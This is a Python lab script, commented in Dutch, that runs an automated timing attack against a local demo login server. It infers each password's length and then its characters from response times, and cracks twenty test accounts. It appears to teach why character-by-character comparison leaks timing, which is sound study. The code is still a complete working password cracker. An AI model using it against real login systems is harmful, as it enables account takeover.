"""
Quick test 4: Automatisch wachtwoorden kraken met timing attack
Kraak alle 20 wachtwoorden karakter voor karakter door response tijden te meten
"""
from client import call_server
import time
import string

print("=" * 80)
print("TIMING ATTACK: Automatisch Wachtwoorden Kraken")
print("=" * 80)
print("NOTE: Make sure the server is running!")
print("=" * 80)
print()

# Alle mogelijke karakters (lowercase letters en cijfers)
CHARS = string.ascii_lowercase + string.digits

# Alle gebruikers  
USERS = [f'user{i}' for i in range(1, 21)]

def measure_response_time(username, password, samples=2):
    """
    Meet de gemiddelde response tijd voor een login poging.
    Gebruikt meerdere samples om ruis te verminderen.
    """
    times = []
    result = None
    for _ in range(samples):
        start = time.time()
        result = call_server(username, password)
        elapsed = (time.time() - start) * 1000
        times.append(elapsed)
    
    return sum(times) / len(times), result

def crack_password_for_user(username, max_length=30):
    """
    Kraak het wachtwoord voor een gebruiker door timing attack.
    """
    print(f"\n{'='*80}")
    print(f"Cracking password for: {username}")
    print(f"{'='*80}")
    
    cracked_password = ""
    
    # Eerst de lengte bepalen door timing te meten
    print("\nStap 1: Bepaal wachtwoordlengte...")
    
    length_timings = []
    
    # Test lengtes van 4 tot 24 met een karakter dat zeker fout is ('x')
    for length in range(4, 25):
        test_pwd = 'x' * length
        avg_time, result = measure_response_time(username, test_pwd, samples=3)
        length_timings.append((length, avg_time))
    
    # Sorteer op tijd (langste eerst)
    length_timings.sort(key=lambda x: x[1], reverse=True)
    
    # Beste lengte is die met de langste tijd (alle karakters worden getest)
    best_length = length_timings[0][0]
    
    print(f"  Top 5 lengtes met langste response tijden:")
    for i, (length, t) in enumerate(length_timings[:5], 1):
        marker = " ← WAARSCHIJNLIJKE LENGTE" if i == 1 else ""
        print(f"    {i}. Lengte {length}: {t:.2f}ms{marker}")
    
    print(f"  → Geschatte lengte: {best_length} karakters")
    
    # Nu karakter voor karakter kraken
    print("\nStap 2: Kraak karakter voor karakter...")
    
    for position in range(best_length):
        print(f"  Pos {position + 1}/{best_length}: ", end='', flush=True)
        
        timings = []
        
        # Probeer alle mogelijke karakters op deze positie
        for char in CHARS:
            # Bouw test wachtwoord: gekraakte chars + test char + padding
            remaining = best_length - len(cracked_password) - 1
            test_password = cracked_password + char + ('x' * remaining)
            
            # Meet response tijd
            avg_time, result = measure_response_time(username, test_password, samples=3)
            timings.append((char, avg_time))
            
            # Als we het goede wachtwoord hebben gevonden
            if "Access Granted" in str(result):
                cracked_password = test_password
                print(f"'{char}' → '{cracked_password}' ✓ GEVONDEN!")
                return cracked_password
        
        # Sorteer op langste tijd
        timings.sort(key=lambda x: x[1], reverse=True)
        best_char = timings[0][0]
        
        # Voeg beste karakter toe
        cracked_password += best_char
        print(f"'{best_char}' ({timings[0][1]:.1f}ms) → '{cracked_password}'")
    
    # We hebben nu een wachtwoord van de juiste lengte, test het
    print(f"\n  → Verificatie van '{cracked_password}'...")
    
    final_time, final_result = measure_response_time(username, cracked_password, samples=2)
    if "Access Granted" in str(final_result):
        print(f"  ✓ CORRECT!")
        return cracked_password
    else:
        # Laatste karakter is mogelijk fout, probeer top 3
        print(f"  ✗ Niet correct, probeer variaties voor laatste karakter...")
        
        # Haal laatste karakter eraf
        base = cracked_password[:-1]
        
        # Probeer alle mogelijkheden voor laatste karakter
        last_char_timings = []
        for char in CHARS:
            test_pwd = base + char
            avg_time, result = measure_response_time(username, test_pwd, samples=1)
            if "Access Granted" in str(result):
                print(f"  ✓ Gevonden: '{test_pwd}'")
                return test_pwd
            last_char_timings.append((char, avg_time))
        
        # Als nog niet gevonden, return beste gok
        last_char_timings.sort(key=lambda x: x[1], reverse=True)
        final_guess = base + last_char_timings[0][0]
        print(f"  → Beste gok: '{final_guess}'")
        return final_guess

# Main cracking routine
print("Starting password cracking attack...")
print("This will take a few minutes...")
print()

# Check server connectivity
print("Testing server connectivity...")
test_time, test_result = measure_response_time('user1', 'test', samples=1)
if "Could not connect" in str(test_result):
    print()
    print("⚠️  ERROR: Cannot connect to server!")
    print("Please start the server first with: python server.py")
    exit(1)
print("✓ Server is reachable")

# Dictionary om resultaten op te slaan
cracked_passwords = {}
start_time = time.time()

# Kraak alle gebruikers
for user in USERS:
    try:
        password = crack_password_for_user(user, max_length=25)
        cracked_passwords[user] = password
    except KeyboardInterrupt:
        print("\n\n⚠️  Cracking interrupted by user")
        break
    except Exception as e:
        print(f"\n⚠️  Error cracking {user}: {str(e)}")
        cracked_passwords[user] = "FAILED"

total_time = time.time() - start_time

# Print samenvatting
print("\n" + "=" * 80)
print("RESULTATEN: Gekraakte Wachtwoorden")
print("=" * 80)
print()
print(f"{'Username':<15} {'Gekraakt Wachtwoord':<30} {'Status':<10}")
print("-" * 80)

success_count = 0
for user in USERS:
    if user in cracked_passwords:
        pwd = cracked_passwords[user]
        
        # Verify
        verify_result = call_server(user, pwd)
        if "Access Granted" in str(verify_result):
            status = "✓ CORRECT"
            success_count += 1
        else:
            status = "✗ FAILED"
        
        print(f"{user:<15} {pwd:<30} {status:<10}")
    else:
        print(f"{user:<15} {'NOT ATTEMPTED':<30} {'⊘ SKIPPED':<10}")

print("-" * 80)
print()
print(f"Totaal tijd: {total_time:.1f} seconden ({total_time/60:.1f} minuten)")
print(f"Succesvol gekraakt: {success_count}/{len(USERS)} wachtwoorden")
print(f"Success rate: {success_count/len(USERS)*100:.1f}%")
print()

if success_count == len(USERS):
    print("🎉 ALLE WACHTWOORDEN SUCCESVOL GEKRAAKT! 🎉")
    print()
    print("Dit demonstreert de gevaarlijke kwetsbaarheid van timing attacks:")
    print("- Character-by-character vergelijking lekt informatie via timing")
    print("- Aanvaller heeft slechts 36 * lengte pogingen nodig")
    print("- In plaats van 36^lengte pogingen bij brute force")
elif success_count > 0:
    print(f"✓ {success_count} wachtwoorden gekraakt via timing attack")
    print(f"⚠ {len(USERS) - success_count} wachtwoorden niet gekraakt (mogelijk noise)")
else:
    print("⚠ Geen wachtwoorden gekraakt")
    print("Mogelijke redenen:")
    print("- Network latency/variance te hoog")
    print("- Server implementatie anders dan verwacht")

print()
print("=" * 80)
